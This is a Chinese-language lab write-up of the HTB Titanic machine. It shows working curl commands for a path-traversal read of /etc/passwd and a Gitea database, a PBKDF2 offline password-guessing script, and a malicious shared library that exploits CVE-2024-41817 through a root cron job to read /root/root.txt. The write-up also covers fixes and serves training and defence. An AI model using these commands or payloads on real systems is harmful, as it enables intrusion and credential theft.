# HTB Titanic — 官方题解母稿

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 原题与复现范围

Titanic 是一台 HTB Linux / Easy 靶机。TryToPwn 使用单个 Ubuntu 22.04 Docker 目标复现预订业务、开发用 Gitea、SSH 用户访问和 ImageMagick AppImage 本地提权路径。靶机没有特权容器、Docker Socket、宿主机挂载或容器逃逸环节。

公开入口：

- `titanic.htb`：邮轮预订应用，HTTP TCP/80
- `dev.titanic.htb`：开发用 Gitea，仍通过 Apache TCP/80 的独立 VHost 访问
- SSH：TCP/22，用户阶段取得凭据后登录 `developer`

Ubuntu 22.04 是基于服务版本指纹及公开资料确定的复现基线。原机的 `/etc/os-release` 未独立取回，因此不声称发行版镜像逐字节一致。原始 Flask 源码仓库当前无法独立下载；预订应用依据公开源码片段和观察到的业务行为重建。Gitea 使用官方 1.22.1 二进制和真实 SQLite 数据库；MySQL Compose 文件仅保留为公开仓库内容，不启动 MySQL 守护进程，因为实际攻击链读取的是 Gitea SQLite。

## 参考资料

- [Hack The Box — Titanic](https://www.hackthebox.com/machines/titanic)
- [Xan — HTB Titanic](https://xanruth.github.io/posts/hackthebox-titanic/)
- [0xJB — Titanic](https://01xjb.github.io/writeups/hackthebox/linux/easy/titanic/)
- [ImageMagick 官方安全公告 GHSA-8rxc-922v-phg8](https://github.com/ImageMagick/ImageMagick/security/advisories/GHSA-8rxc-922v-phg8)
- [NVD — CVE-2024-41817](https://nvd.nist.gov/vuln/detail/CVE-2024-41817)
- [ImageMagick 7.1.1-35 AppRun 源码](https://github.com/ImageMagick/ImageMagick/blob/3b22378a23d59d7517c43b65b1822f023df357a0/app-image/AppRun)
- [Gitea 1.22.1 PBKDF2 实现](https://github.com/go-gitea/gitea/blob/v1.22.1/modules/auth/password/hash/pbkdf2.go)

## 攻击链概览

```text
HTTP booking /download
  -> absolute-path file read
  -> Gitea SQLite database
  -> PBKDF2-HMAC-SHA256 offline recovery
  -> SSH developer / User Flag
  -> writable ImageMagick working directory
  -> root cron invokes vulnerable AppImage
  -> CVE-2024-41817 current-directory shared-library load
  -> target UID 0
  -> Root Flag
```

本 Lab 保留原题两枚 Flag：`developer` 的 User Flag 和系统 `root` 的 Root Flag。中间不增加人为 Web Flag。用户阶段的独立玩家 E2E 已读取并验证 User Flag。Root 阶段的独立玩家 E2E 已验证共享库构造函数以有效 UID 0 执行，并从 `/root/root.txt` 读取实际内容；攻击端随后将该内容与版本化 Manifest 中的 Root Flag 精确比较。
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN user-flag -->
## 第一阶段：预订票据文件读取、Gitea 凭据恢复与 User Flag

### 从正常预订业务开始

首页提供邮轮航程介绍和预订表单。提交姓名、邮箱、电话、出发日期和舱位后，Flask 会将预订信息保存为 JSON 文件，并返回一个下载链接。这个下载功能是正常业务的一部分，并不是单独为题目准备的文件读取接口。

在浏览器中提交一份正常预订，观察响应中的 `/download?ticket=<uuid>.json`。随后检查该接口对 ticket 参数的处理。当前实现中，处理器将用户提供的路径传给：

```python
json_filepath = os.path.join(str(TICKETS_DIR), ticket)
```

Python 的 `os.path.join` 有一个重要语义：如果后续参数是绝对路径，前面的目录参数会被丢弃。因此，下载处理器并没有把读取范围限制在票据目录内。可以用无害系统文件验证这一点：

```sh
curl --get --data-urlencode 'ticket=/etc/passwd' \
  -H 'Host: titanic.htb' http://titanic.htb/download
```

响应包含真实的系统账户记录，说明请求读取的是目标文件系统中的文件，而不是应用模拟出来的文本。

### 枚举开发用 VHost 与公开仓库

检查 HTTP VHost 时，发现另一个名称 `dev.titanic.htb`。在该 VHost 的 Gitea 页面中可以浏览两个公开仓库：

- `developer/flask-app`：预订应用源码和相关文件
- `developer/docker-config`：开发服务的 Compose 配置

这两个仓库是真实运行中的 Gitea 仓库，不是静态仿制页面。下载配置仓库，重点检查 Gitea 的数据目录挂载。配置说明数据持久化在 `/home/developer/gitea/data` 下；Gitea 的 SQLite 数据库位于：

```text
/home/developer/gitea/data/gitea/gitea.db
```

通过相同的文件读取行为下载数据库：

```sh
curl --get --data-urlencode \
  'ticket=/home/developer/gitea/data/gitea/gitea.db' \
  -H 'Host: titanic.htb' http://titanic.htb/download \
  -o gitea.db
file gitea.db
sqlite3 gitea.db '.tables'
```

这里取回的是正在运行的 Gitea SQLite 数据库。不要把仓库中的 Compose 文件与实际启动的数据库服务混为一谈：当前复现没有启动 MySQL，攻击路径依赖的是 Gitea SQLite。

### 理解 Gitea 的密码哈希格式

在 SQLite 的 `user` 表中定位 `developer` 账户：

```sql
SELECT lower_name, passwd, salt, passwd_hash_algo
FROM user
WHERE lower_name = 'developer';
```

该账户使用 Gitea 1.22.1 的 PBKDF2 密码哈希格式。当前配置指定：

```text
pbkdf2$50000$50
```

这表示 PBKDF2-HMAC-SHA256，迭代次数为 50,000，派生密钥长度为 50 字节。需要特别注意 Salt 的编码：Gitea 数据库中保存的是 16 字节随机 Salt 的 32 字符十六进制表示；Gitea 1.22.1 的校验逻辑会先对该字符串执行十六进制解码，再把得到的原始字节传给 PBKDF2。直接把数据库里的十六进制字符当作 Salt 字节，会得到错误结果。

可用 Python 对候选密码进行离线验证：

```python
import hashlib

candidate = "candidate-password"
salt_hex = "database-salt"
iterations = 50000
key_length = 50

digest = hashlib.pbkdf2_hmac(
    "sha256",
    candidate.encode(),
    bytes.fromhex(salt_hex),
    iterations,
    dklen=key_length,
).hex()

print(digest)
```

将计算结果与数据库中的 `passwd` 字段比较。找到匹配的候选后，使用恢复出的凭据登录 SSH，而不是直接把数据库记录当作系统账户：

```sh
ssh developer@titanic.htb
id
whoami
cat /home/developer/user.txt
```

确认身份为 `developer`，并读取该账户拥有的 User Flag。Flag 文件权限为 `developer:developer 0400`。独立玩家 E2E 已从预订业务入口开始，完成票据下载、SQLite 读取、PBKDF2 离线恢复、SSH 登录并取回与发布 Manifest 一致的 User Flag。

## 漏洞根因与修复

文件读取问题来自把用户输入直接作为 `os.path.join` 的后续路径，并且没有验证最终规范化路径仍位于票据目录之下。修复时应先规范化最终路径，再使用 `Path.resolve()` 等方式确认结果仍处于允许目录中；更好的设计是只接受服务器生成的 UUID 文件名，并从数据库或受控映射中查找文件，不接受任意路径。

数据库暴露的前提是文件读取漏洞可以访问 Gitea 的数据目录，而 Gitea 仓库的公开配置又提供了数据库位置线索。修复路径遍历后，仍应限制数据库文件权限、将服务数据放在 Web 进程不可读取的位置，并避免在公开仓库中泄露内部挂载和服务配置。

凭据恢复并不是 PBKDF2 算法被破解，而是数据库哈希允许离线猜测。PBKDF2 的迭代成本只提高每次猜测的计算代价，不能替代足够强的随机密码和适当的密码策略。生产环境应使用长而唯一的密码，避免在不同服务间复用凭据，并按当前组件建议使用更强的密码哈希配置。
<!-- TTP-WRITEUP:STAGE:END user-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN root-flag -->
## 第二阶段：Root Cron 与 ImageMagick AppImage 共享库搜索路径

### 检查本机计划任务

在 SSH 的 `developer` 会话中，先枚举可访问的计划任务和脚本。目标上的图像元数据脚本位于：

```text
/opt/scripts/identify_images.sh
```

脚本内容为：

```bash
cd /opt/app/static/assets/images
truncate -s 0 metadata.log
find /opt/app/static/assets/images/ -type f -name "*.jpg" | xargs /usr/bin/magick identify >> metadata.log
```

它会进入图片目录，清空元数据日志，再使用 ImageMagick 的 `identify` 子命令处理所有 JPG 文件。对应的 cron 配置以 root 身份每分钟执行该脚本：

```text
* * * * * root /opt/scripts/identify_images.sh
```

开发者不能修改脚本本身，但图片目录的权限值得进一步检查：

```sh
stat -c '%U:%G %a %n' /opt/app/static/assets/images
```

目录属于 `root:developer`，权限为 `0770`。因此，`developer` 可以在 root 定时任务执行 ImageMagick 时控制它的当前工作目录内容。这形成了一个权限边界：root 进程会在一个低权限用户可写的目录中启动图像处理程序。

### 确认受影响的 ImageMagick 构建

检查程序版本：

```sh
/usr/bin/magick --version
```

目标使用官方 ImageMagick 7.1.1-35 AppImage。这里必须区分 AppImage 与 Ubuntu 软件仓库中的普通 ImageMagick 包：CVE-2024-41817 的根因位于这个 AppImage 自带的 `AppRun` 包装脚本，不能仅凭上游版本号相同就认为发行版包具有相同行为。

官方 AppRun 在设置 `MAGICK_CONFIGURE_PATH` 和 `LD_LIBRARY_PATH` 时，会把若干目录拼接到环境变量中。其中一部分配置目录仍引用旧的 `7.0.9` 路径；这些目录不存在时，`readlink -f` 会产生空路径分量。此外，当原有 `LD_LIBRARY_PATH` 未设置时，拼接结果会留下一个尾部冒号。

在 Linux 动态链接器的搜索路径语义中，空路径分量表示当前工作目录。由于 root cron 启动 ImageMagick 时的当前目录正是开发者可写的图片目录，动态链接器可能从该目录加载攻击者放置的共享库。这属于 CWE-427：Uncontrolled Search Path Element。

### 通过真实计划任务读取 Root Flag

这条路径不需要获得交互式 root shell。攻击端使用前一阶段恢复的 developer 凭据，将名为 `libxcb.so.1` 的共享库上传到图片目录。真实 root cron 随后调用官方 ImageMagick AppImage；AppRun 中的空 `LD_LIBRARY_PATH` 路径分量使动态链接器把当前工作目录纳入共享库搜索路径。

共享库构造函数在 ImageMagick 进程启动时以 UID 0 执行。它打开权限为 `root:root 0400` 的 `/root/root.txt`，将内容写入 `/home/developer/appimage-root-proof`，再把证明文件设为 `0644`。这是由攻击载荷创建的临时取回通道，不是靶机预先提供的 Flag 接口。

用于复现该行为的共享库核心代码如下：

```c
#include <stdio.h>
#include <sys/stat.h>

__attribute__((constructor)) static void retrieve_root_flag(void) {
    FILE *src = fopen("/root/root.txt", "r");
    FILE *dst = fopen("/home/developer/appimage-root-proof", "w");
    if (src == NULL || dst == NULL) return;
    int ch;
    while ((ch = fgetc(src)) != EOF) fputc(ch, dst);
    fclose(src);
    fclose(dst);
    chmod("/home/developer/appimage-root-proof", 0644);
}
```

在 developer 会话中编译并上传：

```sh
$ gcc -shared -fPIC -O2 -o libxcb.so.1 root-read.c
$ scp libxcb.so.1 developer@titanic.htb:/opt/app/static/assets/images/libxcb.so.1
```

等待真实 root cron 再次执行图像处理任务，然后读取由 root 创建的证明文件：

```sh
$ ssh developer@titanic.htb 'stat -c "%u:%g:%a" /home/developer/appimage-root-proof'
0:0:644
$ ssh developer@titanic.htb 'cat /home/developer/appimage-root-proof'
```

独立玩家 E2E 以同样的玩家权限上传共享库、等待计划任务并读取证明文件；攻击端将完整内容与版本化 Release Manifest 中的 Root Flag 精确比较，测试不在日志中打印 Flag 值。测试完成后，攻击端删除上传的共享库和证明文件，避免残留载荷影响后续计划任务。

### Root Flag 验证边界

这里验证的是通过真实 CVE-2024-41817 权限边界，在 root 进程上下文读取受保护的 Root Flag，并经攻击者可读的文件取回；它不是通过 `docker exec`、挂载目标文件或直接读取 Manifest 取得 Flag，也不意味着获得了交互式 root shell。

## 漏洞根因与修复

根因是高权限程序使用了包含空路径分量的动态库搜索路径，同时在低权限用户可写的当前工作目录中运行。修复应升级到已修复的 ImageMagick AppImage 版本（7.1.1-36 或更高版本），并确保 AppRun 不会将空路径分量加入 `LD_LIBRARY_PATH` 或 `MAGICK_CONFIGURE_PATH`。即使升级，也应避免 root 计划任务在低权限用户可写的目录中执行外部程序。

对于计划任务，应将输入目录与程序工作目录分离：root 任务只读取由低权限服务账户写入、但不能控制加载路径或配置搜索路径的内容；对文件使用安全的目录句柄和权限策略；清晰限制服务账户对 root 任务使用目录的写权限。单纯把脚本设为 root 所有并不能修复它依赖的目录和动态链接器信任边界。
<!-- TTP-WRITEUP:STAGE:END root-flag -->
